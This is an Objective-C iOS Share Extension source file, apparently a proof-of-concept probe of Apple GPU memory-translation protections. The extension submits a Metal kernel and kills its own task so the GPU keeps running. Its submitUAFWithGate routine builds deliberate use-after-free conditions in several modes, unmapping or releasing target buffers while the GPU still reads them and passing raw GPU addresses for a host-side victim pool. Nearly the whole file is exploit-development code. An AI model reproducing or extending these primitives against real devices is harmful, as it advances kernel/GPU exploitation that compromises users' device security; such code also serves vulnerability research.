/*
 * GPUCanary — the client half of the SPTM UAT canary, running as a Share
 * Extension so iOS launches it as a real second task (posix_spawn is denied
 * to a sandboxed host app).
 *
 * The host app creates the app-group file, presents the share sheet, and
 * waits. This extension maps the same file, submits one long-running Metal
 * kernel through its own device/queue, records `submitted`, and _exit()s
 * without waiting for the GPU. The host then writes `go`; a `marker` after
 * that means the GPU kept translating through a context whose task is gone.
 */

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <Metal/Metal.h>

#include <fcntl.h>
#include <sys/file.h>
#include <sys/mman.h>
#include <unistd.h>

#include "gpu_canary.h"

static NSString *const kAppGroup = @"group.com.roooot.lara.AMZ9N7PASY";

@interface GPUCanaryViewController : UIViewController
@end

@interface GPUCanaryViewController ()
- (void)submitUAFWithGate:(gpu_canary_t *)c dir:(NSURL *)dir mode:(uint32_t)mode;
@end

@implementation GPUCanaryViewController

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor clearColor];
    [self runCanary];
}

- (void)fail:(uint32_t)code {
    _exit((int)code);
}

- (void)runCanary {
    NSURL *dir = [[NSFileManager defaultManager]
                  containerURLForSecurityApplicationGroupIdentifier:kAppGroup];
    if (!dir) [self fail:0xE0];

    NSString *path = [[dir URLByAppendingPathComponent:@"gpu_canary.bin"] path];
    int fd = open(path.UTF8String, O_RDWR);
    if (fd < 0) [self fail:0xE1];

    void *base = mmap(NULL, GPU_CANARY_BYTES, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    close(fd);
    if (base == MAP_FAILED) [self fail:0xE2];

    gpu_canary_t *c = (gpu_canary_t *)base;

    /*
     * Death proof: hold an exclusive flock for the life of this process.
     * The host cannot take the lock until the kernel closes our fds at exit,
     * so "host acquired the lock" means this extension task is gone.
     */
    NSString *lockPath = [[dir URLByAppendingPathComponent:@"gpu_canary.lock"] path];
    int lockFd = open(lockPath.UTF8String, O_CREAT | O_RDWR, 0644);
    if (lockFd < 0) {
        gpu_canary_store(c, 7, 0xD1);
        [self fail:0xD1];
    }
    if (flock(lockFd, LOCK_EX) != 0) {
        gpu_canary_store(c, 7, 0xD2);
        [self fail:0xD2];
    }

    gpu_canary_store(c, 8, (uint32_t)getpid());
    gpu_canary_store(c, 6, 1); /* helper_ready */

    uint32_t mode = gpu_canary_load(c, 9);
    if (mode == 0 || mode == 1 || mode == 3 || mode == 4 || mode == 5 || mode == 6 || mode == 7) {
        [self submitUAFWithGate:c dir:dir mode:mode];
    }

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { gpu_canary_store(c, 7, 0xC1); [self fail:0xC1]; }

    id<MTLCommandQueue> queue = [dev newCommandQueue];
    if (!queue) { gpu_canary_store(c, 7, 0xC2); [self fail:0xC2]; }

    NSString *libPath = [[NSBundle mainBundle] pathForResource:@"gpuworker" ofType:@"metallib"];
    if (!libPath) { gpu_canary_store(c, 7, 0xC3); [self fail:0xC3]; }

    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithURL:[NSURL fileURLWithPath:libPath] error:&err];
    if (!lib) { gpu_canary_store(c, 7, 0xC4); [self fail:0xC4]; }

    id<MTLFunction> fn = [lib newFunctionWithName:@"canary"];
    if (!fn) { gpu_canary_store(c, 7, 0xC5); [self fail:0xC5]; }

    id<MTLComputePipelineState> pso = [dev newComputePipelineStateWithFunction:fn error:&err];
    if (!pso) { gpu_canary_store(c, 7, 0xC6); [self fail:0xC6]; }

    id<MTLBuffer> buf = [dev newBufferWithBytesNoCopy:base
                                               length:GPU_CANARY_BYTES
                                              options:MTLResourceStorageModeShared
                                          deallocator:nil];
    if (!buf) { gpu_canary_store(c, 7, 0xC7); [self fail:0xC7]; }

    id<MTLCommandBuffer> cb = [queue commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!cb || !enc) { gpu_canary_store(c, 7, 0xC8); [self fail:0xC8]; }

    uint32_t limit = 1500000000u;
    [enc setComputePipelineState:pso];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBytes:&limit length:sizeof(limit) atIndex:1];
    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1)
        threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
    [enc endEncoding];
    [cb commit];

    gpu_canary_store(c, 5, 1); /* submitted */

    /* Let the command processor start the kernel before the task dies. */
    for (int i = 0; i < 100; i++) {
        if (gpu_canary_load(c, 0) != 0) break;
        usleep(100);
    }

    _exit(0);
}

/*
 * UAF trial. mode 0: target is a second app-group file (host keeps it
 * mapped, validates the split-buffer path). mode 1: target is anonymous and
 * client-only; the host allocates a victim pool after this task dies.
 */
- (void)submitUAFWithGate:(gpu_canary_t *)c dir:(NSURL *)dir mode:(uint32_t)mode {
    void *target = MAP_FAILED;
    if (mode == 0 || mode == 3 || mode == 5) {
        NSString *tp = [[dir URLByAppendingPathComponent:@"gpu_canary_target.bin"] path];
        int tfd = open(tp.UTF8String, O_RDWR);
        if (tfd < 0) { gpu_canary_store(c, 7, 0xE3); [self fail:0xE3]; }
        if (mode == 3) fcntl(tfd, F_NOCACHE, 1);
        target = mmap(NULL, GPU_CANARY_BYTES, PROT_READ | PROT_WRITE, MAP_SHARED, tfd, 0);
        close(tfd);
        if (mode == 3 || mode == 5) {
            /* Gate flag proves the client reached the target; the target's
             * own contents are not relied on after reuse (iOS may zero it). */
            ((volatile uint32_t *)target)[1] = 0xC0FFEE11u;
            gpu_canary_store(c, 2, 0xC0FFEE11u);
        }
    } else {
        target = mmap(NULL, GPU_CANARY_BYTES, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANON, -1, 0);
        if (mode == 4 || mode == 6 || mode == 7) {
            gpu_canary_store(c, 2, 0xC0FFEE11u);
        }
    }
    if (target == MAP_FAILED) { gpu_canary_store(c, 7, 0xE4); [self fail:0xE4]; }

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { gpu_canary_store(c, 7, 0xC1); [self fail:0xC1]; }

    id<MTLCommandQueue> queue = [dev newCommandQueue];
    if (!queue) { gpu_canary_store(c, 7, 0xC2); [self fail:0xC2]; }

    NSString *libPath = [[NSBundle mainBundle] pathForResource:@"gpuworker" ofType:@"metallib"];
    if (!libPath) { gpu_canary_store(c, 7, 0xC3); [self fail:0xC3]; }

    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithURL:[NSURL fileURLWithPath:libPath] error:&err];
    if (!lib) { gpu_canary_store(c, 7, 0xC4); [self fail:0xC4]; }

    id<MTLFunction> fn = [lib newFunctionWithName:(mode == 7 ? @"uaf_ab" : @"uaf")];
    if (!fn) { gpu_canary_store(c, 7, 0xC5); [self fail:0xC5]; }

    id<MTLComputePipelineState> pso = [dev newComputePipelineStateWithFunction:fn error:&err];
    if (!pso) { gpu_canary_store(c, 7, 0xC6); [self fail:0xC6]; }

    id<MTLBuffer> gateBuf = [dev newBufferWithBytesNoCopy:(void *)c
                                                   length:GPU_CANARY_BYTES
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];
    id<MTLBuffer> targetBuf = nil;
    id<MTLBuffer> argsBuf = nil;
    if (mode == 7) {
        targetBuf = [dev newBufferWithBytesNoCopy:target
                                           length:GPU_CANARY_BYTES
                                          options:MTLResourceStorageModeShared
                                      deallocator:nil];
        if (!targetBuf) { gpu_canary_store(c, 7, 0xC7); [self fail:0xC7]; }
        argsBuf = [dev newBufferWithLength:sizeof(uint64_t)
                                   options:MTLResourceStorageModeShared];
        if (!argsBuf) { gpu_canary_store(c, 7, 0xCD); [self fail:0xCD]; }
        *(uint64_t *)argsBuf.contents = (uint64_t)targetBuf.gpuAddress;
        if (!gateBuf) { gpu_canary_store(c, 7, 0xC7); [self fail:0xC7]; }
    } else {
        targetBuf = [dev newBufferWithBytesNoCopy:target
                                           length:GPU_CANARY_BYTES
                                          options:MTLResourceStorageModeShared
                                      deallocator:nil];
        if (!gateBuf || !targetBuf) { gpu_canary_store(c, 7, 0xC7); [self fail:0xC7]; }
    }

    uint32_t limit = 1500000000u;
    id<MTLCommandBuffer> cb = (mode == 6)
        ? [queue commandBufferWithUnretainedReferences]
        : [queue commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!cb || !enc) { gpu_canary_store(c, 7, 0xC8); [self fail:0xC8]; }

    [enc setComputePipelineState:pso];
    [enc setBuffer:gateBuf offset:0 atIndex:0];
    if (mode == 7) {
        [enc setBuffer:argsBuf offset:0 atIndex:1];
    } else {
        [enc setBuffer:targetBuf offset:0 atIndex:1];
    }
    [enc setBytes:&limit length:sizeof(limit) atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1)
        threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
    [enc endEncoding];
    [cb commit];

    gpu_canary_store(c, 5, 1);

    if (mode == 6) {
        /* Unretained command buffer: drop the buffer object and unmap the
         * target now, while the GPU is still using it. */
        targetBuf = nil;
        munmap(target, GPU_CANARY_BYTES);
    }

    for (int i = 0; i < 1000; i++) {
        if (gpu_canary_load(c, 0) != 0) break;
        usleep(100);
    }

    if (mode == 7) {
        /* Kernel is now spinning on the gate. Free the target while the
         * retained command buffer keeps the gate/argument buffer alive. */
        targetBuf = nil;
        munmap(target, GPU_CANARY_BYTES);
    }

    _exit(0);
}

@end
